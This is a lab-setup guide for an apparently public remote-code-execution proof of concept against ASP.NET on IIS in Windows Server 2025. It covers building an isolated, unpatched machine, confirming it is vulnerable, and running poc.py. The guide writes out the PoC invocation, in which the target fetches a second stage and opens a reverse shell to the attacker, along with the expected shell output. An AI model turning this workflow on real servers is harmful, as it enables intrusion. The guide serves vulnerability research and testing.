# Building the lab machine

How to make a Windows Server 2025 machine that this PoC works on, from Microsoft's evaluation
media, and how to check it. Two routes: by hand in any hypervisor, or unattended with QEMU/KVM
on Linux. The unattended route is the one that was run for this repository.

## What the machine must look like

| Item | Vulnerable state |
|---|---|
| Operating system | Windows Server 2025, Standard or Datacenter, Desktop Experience or Server Core. The Evaluation edition is enough. |
| .NET Framework | The one that comes with Windows (in-box 4.8.1, `System.Web.dll` 4.8.9316.0), without a cumulative update from December 2026 or later |
| Web server | IIS with ASP.NET 4.x, installed by the commands below, with the stock Default Web Site: no application, no `web.config` in `C:\inetpub\wwwroot` |
| Network | Reachable on TCP 80 from the attacking computer, and able to reach the attacking computer on TCP 8000 and 4444 (the two ports the PoC uses) |
| Updates | None. Keep the machine off the internet or stop updates before you connect it: the December 2026 updates fix this |

Nothing else is needed: no ASP.NET application of your own, no setting changed in IIS.

## 1. By hand, in any hypervisor

1. Get the ISO. Evaluation Center:
   https://www.microsoft.com/en-us/evalcenter/download-windows-server-2025 (a registration form
   opens the link). The file used here was
   `26100.32230.260111-0550.lt_release_svc_refresh_SERVER_EVAL_x64FRE_en-us.iso`, sha256
   `7b052573ba7894c9924e3e87ba732ccd354d18cb75a883efa9b900ea125bfd51`. A later refresh has the
   same in-box .NET unless it already carries the fix, which the check in section 4 tells you.
2. Create the machine: 2 CPUs or more, 4 GB of memory, 60 GB of disk, a network adapter that
   meets the network row above. Do not give it internet access.
3. Install from the ISO. Choose **Windows Server 2025 Standard (Desktop Experience)**, or
   **Windows Server 2025 Datacenter (Core)** for Server Core. Custom install, on the unallocated
   disk. No product key. Set the Administrator password.
4. As soon as you are logged on (the desktop, or the command prompt of Server Core), open
   PowerShell as Administrator and run:

       New-Item -Path "HKLM:\SOFTWARE\Policies\Microsoft\Windows\WindowsUpdate\AU" -Force | Out-Null
       Set-ItemProperty "HKLM:\SOFTWARE\Policies\Microsoft\Windows\WindowsUpdate\AU" -Name NoAutoUpdate -Value 1
       Stop-Service wuauserv -ErrorAction SilentlyContinue
       Set-Service wuauserv -StartupType Disabled
       Install-WindowsFeature Web-Server,Web-Net-Ext45,Web-Asp-Net45,Web-ISAPI-Ext,Web-ISAPI-Filter
       New-NetFirewallRule -DisplayName "HTTP-80-In" -Direction Inbound -Protocol TCP -LocalPort 80 -Action Allow -Profile Any

   The last line opens the port in case the role has not done it; run it once, a second run adds
   a second identical rule. These are the features of the unattended machines of section 2.
5. Browse to `http://<machine-ip>` from another machine: the default IIS page must show.
6. Go to section 4.

On Server Core, `sconfig` (the menu at the command prompt) has the same updates setting and a
console to type `powershell` into.

## 2. Unattended, with QEMU/KVM on Linux

`Autounattend.xml` in this repository is the answer file. It wipes the first disk, installs the
image named by its index without a product key, sets one Administrator password, and turns on
WinRM with a firewall rule for port 80 at the first logon.

### Prepare

    sudo apt install qemu-kvm genisoimage
    W=~/nemesiis-lab; mkdir -p $W/unattend
    ISO=/path/to/26100.32230.260111-0550.lt_release_svc_refresh_SERVER_EVAL_x64FRE_en-us.iso
    PASS='<administrator password>'
    sed -e "s|@@PASSWORD@@|$PASS|g" -e "s|@@COMPUTERNAME@@|WS2025LAB|g" -e "s|@@IMAGEINDEX@@|2|g" \
        Autounattend.xml > $W/unattend/Autounattend.xml
    genisoimage -quiet -J -r -V UNATTEND -o $W/unattend.iso $W/unattend/Autounattend.xml
    qemu-img create -f qcow2 $W/server2025.qcow2 60G

Image index 2 is Windows Server 2025 Standard (Desktop Experience); 3 is Windows Server 2025
Datacenter (Core). The password is in plain text in the answer file: keep both files to yourself
and delete them afterwards.
Use a password without `|`, `&` or `\`, which the `sed` line cannot carry.

### Install

    qemu-system-x86_64 -enable-kvm -cpu host -machine pc -m 4096 -smp 4 -name server2025 \
      -drive file=$W/server2025.qcow2,if=ide,index=0,media=disk \
      -drive file=$ISO,if=ide,index=2,media=cdrom \
      -drive file=$W/unattend.iso,if=ide,index=3,media=cdrom \
      -device e1000,netdev=n0 \
      -netdev user,id=n0,restrict=on,hostfwd=tcp:127.0.0.1:15997-:5985,hostfwd=tcp:127.0.0.1:18287-:80 \
      -boot order=c -display none -vga std -monitor unix:$W/server2025-mon.sock,server,nowait &

- BIOS (`-machine pc`, IDE disk, `e1000`): the answer file uses an MBR layout and the ISO has no
 virtio drivers.
- `restrict=on` keeps the machine off the network; the two `hostfwd` reach WinRM and IIS on the
  host only. Section 3 says what to change for the reverse shell.
- Readiness: a TCP connect to a forwarded port always succeeds, so ask WinRM:

      curl -s -o /dev/null -w '%{http_code}\n' http://127.0.0.1:15997/wsman     # 405 when it is up

### IIS, then close the installation

Run these on the machine, as Administrator. Either at the console (start QEMU with a display and
log on once: the answer file logs Administrator on automatically one time), or over WinRM from
Linux with `pywinrm`:

    pip install pywinrm
    cat > run.ps1.py <<'PY'
    import sys, winrm
    session = winrm.Session("http://127.0.0.1:15997/wsman", auth=("Administrator", sys.argv[1]), transport="ntlm")
    result = session.run_ps(open(sys.argv[2], encoding="utf-8").read())
    print(result.std_out.decode(errors="replace"), result.std_err.decode(errors="replace"), result.status_code)
    PY
    python3 run.ps1.py '<administrator password>' iis.ps1

`iis.ps1` (keep such scripts small: WinRM takes a few kilobytes):

    $ErrorActionPreference = 'Continue'
    New-Item -Path "HKLM:\SOFTWARE\Policies\Microsoft\Windows\WindowsUpdate\AU" -Force | Out-Null
    Set-ItemProperty "HKLM:\SOFTWARE\Policies\Microsoft\Windows\WindowsUpdate\AU" -Name NoAutoUpdate -Value 1
    Stop-Service wuauserv -ErrorAction SilentlyContinue
    Set-Service wuauserv -StartupType Disabled
    $r = Install-WindowsFeature -Name Web-Server,Web-Net-Ext45,Web-Asp-Net45,Web-ISAPI-Ext,Web-ISAPI-Filter
    "Success=$($r.Success) RestartNeeded=$($r.RestartNeeded)"
    Get-Service W3SVC, WAS | ForEach-Object { "service {0} {1}" -f $_.Name, $_.Status }

`finish.ps1`, afterwards: it removes the automatic logon and the copies of the answer file,
which contain the password:

    Set-ItemProperty 'HKLM:\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Winlogon' AutoAdminLogon '0'
    Remove-ItemProperty 'HKLM:\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Winlogon' DefaultPassword -ErrorAction SilentlyContinue
    Get-ChildItem C:\Windows\Panther -Filter unattend*.xml -Recurse -ErrorAction SilentlyContinue | Remove-Item -Force

Then shut the machine down from inside (`Stop-Computer`), and boot it later without the two CDs:

    qemu-system-x86_64 -enable-kvm -cpu host -machine pc -m 4096 -smp 4 -name server2025 \
      -drive file=$W/server2025.qcow2,if=ide,index=0,media=disk \
      -device e1000,netdev=n0 \
      -netdev user,id=n0,restrict=on,hostfwd=tcp:127.0.0.1:15997-:5985,hostfwd=tcp:127.0.0.1:18287-:80 \
      -boot order=c -display none -vga std -monitor unix:$W/server2025-mon.sock,server,nowait &

Take a snapshot of the disk now, so that you can return to this state.

### What went wrong while this was set up

- A product key in the answer file made Setup ignore the image index and stop at the edition
  page. Without a key, the evaluation edition installs without a question.
- `WillWipeDisk` belongs under `Disk`. A second copy directly under `DiskConfiguration` left
  Setup at "Setup is starting" forever.
- First-logon command lines of 430 characters did not run; every line in the file is below 170.
- The network of QEMU's user mode is Public, and `winrm quickconfig` wants Private: the answer
  file waits 20 seconds and sets the profile first. The tool is `winrm.cmd` on Server 2016 and
  2019.

## 3. Network

- The attacking computer must reach TCP 80 of the machine, and the machine must reach TCP 8000
  (the second stage) and TCP 4444 (the shell) of the attacking computer. Host-only, NAT and
  bridged all work when they allow that.
- Under QEMU user networking, start the machine without `restrict=on`, and name QEMU's gateway
  from inside the machine, 10.0.2.2 by default, as callback and shell address when the PoC runs
  on the host itself:

      python3 poc.py --target http://127.0.0.1:18287 --callback 10.0.2.2:8000 --shell 10.0.2.2:4444

- In the Hack The Box VPN, use the machine's address as the target and your VPN address as
  callback and shell address. The tool refuses public addresses; `--any-address` lifts that.

## 4. Check the machine

In PowerShell on the machine:

    (Get-Item C:\Windows\Microsoft.NET\Framework64\v4.0.30319\System.Web.dll).VersionInfo.FileVersion
    Get-ChildItem C:\Windows\WinSxS -Directory -Filter '*netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.*' | Select-Object -ExpandProperty Name
    Test-Path C:\inetpub\wwwroot\web.config
    (Invoke-WebRequest http://127.0.0.1/ -UseBasicParsing).StatusCode

Expected on the unpatched machine:

| Command | Result |
|---|---|
| File version | starts with `4.8.9316.0` on the image used here; the line goes on with ` built by: ...`. A higher version after an update is the fixed state. |
| WinSxS names | two directories: `amd64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15912.0_none_a9a412720117039d` and `x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15912.0_none_f151494915932ca3`. These two are built into `poc.py`. The machine has 40 `netfx4-aspnet_webadmin_*` components in all; only these two hold `default.aspx`. |
| `web.config` | `False` |
| Status code | `200` |

The names are those of this image. A Windows Server 2025 with another component version needs
its own names: pass them with `--winsxs`.

## 5. Run the PoC

From the attacking computer (Python 3, standard library only; run here with Python 3.14 on Linux):

    python3 poc.py --target http://<machine-ip> --callback <attacker-ip>:8000 --shell <attacker-ip>:4444 --run "hostname && whoami"

Expected when it works:

    [*] second stage on port 8000, shell listener on port 4444
    [*] request answered: 500 Internal Server Error
    [*] second stage fetched by <machine-ip>
    [*] shell connected from <machine-ip>
    C:\><machine name>
    iis apppool\defaultapppool

Exit code 0. The `500` is expected: ASP.NET raises its "leading .." error after the injected
code has run. For a shell to type in, leave out `--run`.

## 6. Patched control

On a copy of the machine, install the cumulative updates of December 2026 or later and restart.
The same command then ends with:

    [*] request answered: 400 Bad Request
    [*] no shell connected

Exit code 1. This control was run here on Windows Server 2022 with the December update
(`System.Web.dll` 4.8.4813.0), not on Server 2025.

## Other Windows versions

The same steps with another evaluation ISO give a machine for Windows Server 2022, 2019 or 2016
(2019 and 2016: use the answer file as it is, with their image indexes). The built-in WinSxS
names of `poc.py` are those of Windows Server 2025: pass the names of the other version with
`--winsxs`. They are in the README of the public PoC,
https://github.com/dinosn/CVE-2026-142748.

## What was run, and what was not

- Run on 2026-12-09: section 2 for both images (Desktop Experience with index 2, Server Core
  with index 3) from the ISO named above; the checks of section 4 on both; the PoC of section 5
  on both.
- The commands of section 1 step 4, `iis.ps1`, `finish.ps1` and the `pywinrm` runner were run
  over WinRM on a Windows Server 2022 machine: no error, the web services running, the update
  service disabled, the firewall rule created.
- Also run: Windows Server 2022 with .NET Framework 4.8 before the update, and with the update,
  as the patched control.
- Not run: the by-hand install of section 1 as a whole (its commands are the ones above), other
  hypervisors, a patched Windows Server 2025.
